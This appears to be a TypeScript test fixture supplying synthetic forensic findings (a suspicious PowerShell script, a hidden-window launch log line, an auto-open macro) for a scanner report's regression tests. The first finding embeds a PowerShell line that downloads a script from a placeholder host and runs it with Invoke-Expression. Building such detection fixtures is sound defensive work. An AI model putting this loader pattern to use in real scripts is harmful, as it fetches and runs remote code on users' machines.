import { classify } from '../../src/main/events'
import type { Handover } from '../../src/main/handover'

/** Synthetic evidence shared by the report regression tests and visual preview. */
export function handoverFixture(): Handover {
  const records = [
    {
      type: 'THOR assessment', meta: { level: 'Alert', module: 'Filescan', time: '2026-10-24T08:42:10Z', hostname: 'LAB-WS-042', scan_id: 'S-DEMO-042' },
      message: 'Suspicious PowerShell script found', score: 95, log_version: 'v3.0.0',
      subject: {
        type: 'file', path: 'C:\\Users\\analyst\\AppData\\Local\\Temp\\update-service.ps1', extension: 'ps1', size: 2847, exists: 'yes', magic_header: 'ASCII',
        hashes: { md5: '9f86d081884c7d659a2feaa0c55ad015', sha1: 'a9993e364706816aba3e25717850c26c9cd0d89d', sha256: '9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08' },
        file_times: { created: '2026-10-23T22:14:02Z', modified: '2026-10-23T22:14:04Z' },
        permissions: { owner: 'LAB\\analyst', group: 'Users' },
        content: { type: 'text', length: 2847, elements: [{ offset: 0, data: { encoding: 'plain', data: '# Synthetic evidence for handover preview\n$client = New-Object Net.WebClient\n$payload = $client.DownloadString("https://updates.example.invalid/stage.ps1")\nInvoke-Expression $payload' } }] }
      },
      reasons: [
        { summary: 'A script downloads PowerShell content and executes it in memory.', signature: { rule_name: 'SUSP_PowerShell_Download_Execute', kind: 'YARA Rule', score: 75, description: 'Detects a download-and-execute sequence commonly used by staged loaders.', author: 'THOR demo rules', date: '2026-10-01', tags: ['execution', 'powershell', 'T1059.001'], reference: ['https://attack.mitre.org/techniques/T1059/001/'] }, matched: [{ field: '/content', offset: 42, data: { encoding: 'plain', data: 'New-Object Net.WebClient' } }, { field: '/content', offset: 161, data: { encoding: 'plain', data: 'Invoke-Expression $payload' } }] },
        { summary: 'The file is stored in a user-writable temporary directory.', signature: { rule_name: 'SUSP_Script_Temp_Location', kind: 'Filename IOC', score: 20, tags: ['temporary-file'] }, matched: [{ field: '/path', offset: 0, data: { encoding: 'plain', data: 'C:\\Users\\analyst\\AppData\\Local\\Temp\\update-service.ps1' } }] }
      ], reason_count: 2,
      context: [{ object: { type: 'file', path: 'C:\\Users\\analyst\\Downloads\\invoice.zip', exists: 'yes' }, relations: [{ relation_type: 'extracted from', relation_name: 'archive' }] }]
    },
    {
      type: 'THOR assessment', meta: { level: 'Warning', module: 'Logscan', time: '2026-10-24T08:47:03Z', hostname: 'LAB-WS-042', scan_id: 'S-DEMO-042' },
      message: 'Suspicious command recorded in the application log', score: 70, log_version: 'v3.0.0',
      subject: { type: 'log line', line_index: 1842, line: '2026-10-23 22:14:05 user=LAB\\analyst process=powershell.exe command="-NoProfile -WindowStyle Hidden -File update-service.ps1" result=started' },
      reasons: [{ summary: 'PowerShell was started with a hidden window.', signature: { rule_name: 'SUSP_PowerShell_Hidden_Window', kind: 'Sigma Rule', score: 70, tags: ['defense-evasion'] }, matched: [{ field: '/line', offset: 86, data: { encoding: 'plain', data: '-WindowStyle Hidden' } }] }], reason_count: 1,
      context: [{ object: { type: 'file', path: 'C:\\ProgramData\\ExampleApp\\Logs\\activity.log' }, relations: [{ relation_type: 'contained in', relation_name: 'log file' }] }],
      issues: [{ category: 'truncated', affected: '/subject/line', description: 'Truncated due to length' }]
    },
    {
      type: 'THOR assessment', meta: { level: 'Notice', module: 'Filescan', time: '2026-10-24T08:49:12Z' },
      message: 'Document with an auto-open macro', score: 40,
      subject: { type: 'file', path: 'C:\\Users\\analyst\\Downloads\\invoice.docm', size: 18432, unpack_source: ['ZIP'] },
      reasons: [{ summary: 'An auto-open macro was found in the document.', signature: { rule_name: 'SUSP_Office_AutoOpen', kind: 'YARA Rule', score: 40 }, matched: [{ field: '/content', offset: 250, data: { encoding: 'plain', data: 'Sub AutoOpen()' } }] }], reason_count: 1
    }
  ]
  return {
    version: 1, exportedAt: '2026-10-24T09:15:00Z', selection: 'All findings marked relevant at export time, regardless of list filters.',
    scan: {
      config: { id: 'demo-042', evidenceLabel: 'Workstation image · synthetic example', sourceHostname: 'LAB-WS-042', mode: 'lab', roots: [{ path: '/mnt/evidence/WS-042' }], mappings: [{ current: '/mnt/evidence/WS-042', original: 'C:\\' }], targetOs: 'Windows', threads: 4, excludePaths: ['\\\\Windows\\\\WinSxS\\\\'], fileSizeLimit: '200MB', auditTrail: false, outputDir: '/cases/demo-042', createdAt: '2026-10-24T08:30:00Z' },
      state: 'Completed with issues', startedAt: '2026-10-24T08:31:00Z', endedAt: '2026-10-24T08:57:42Z', exitCode: 0, counts: { Alert: 2, Warning: 12, Notice: 38 }, issueCount: 1, issueErrors: 0, infoAssessments: 9, partial: false, progress: { stale: false, completed: 126804, total: 126804 }, jsonPath: '/cases/demo-042/thor.jsonl', thorVersion: '11.0.0-demo', signatureVersion: '2026/10/24-080000',
      sourceHealth: [{ path: '/mnt/evidence/WS-042', status: 'available', checkedAt: '2026-10-24T08:57:42Z' }]
    },
    issues: [{ seq: 0, origin: 'thor', level: 'Warning', module: 'Filescan', time: '2026-10-24T08:50:01Z', message: 'One archive could not be opened.', detail: 'C:\\Users\\analyst\\Documents\\private.zip: password protected' }],
    findings: records.map((record, i) => {
      const ev = classify(record)
      if (ev.kind !== 'finding') throw new Error('Invalid handover fixture')
      return { key: `demo-record-${i + 1}`, row: { ...ev.row, seq: i, relevant: { at: '2026-10-24T09:10:00Z' } }, record, ...(i < 2 ? { note: { updatedAt: '2026-10-24T09:12:00Z', text: i === 0 ? 'The script and the log entry share the same filename and a two-second time window. Treat these as related evidence.\n\nNext steps: correlate the download URL with proxy logs and confirm whether the downloaded stage executed.' : 'Correlate with finding 01. The log confirms a process launch, but does not establish whether the script completed. The logged line was truncated by THOR.' } } : {}) }
    })
  }
}
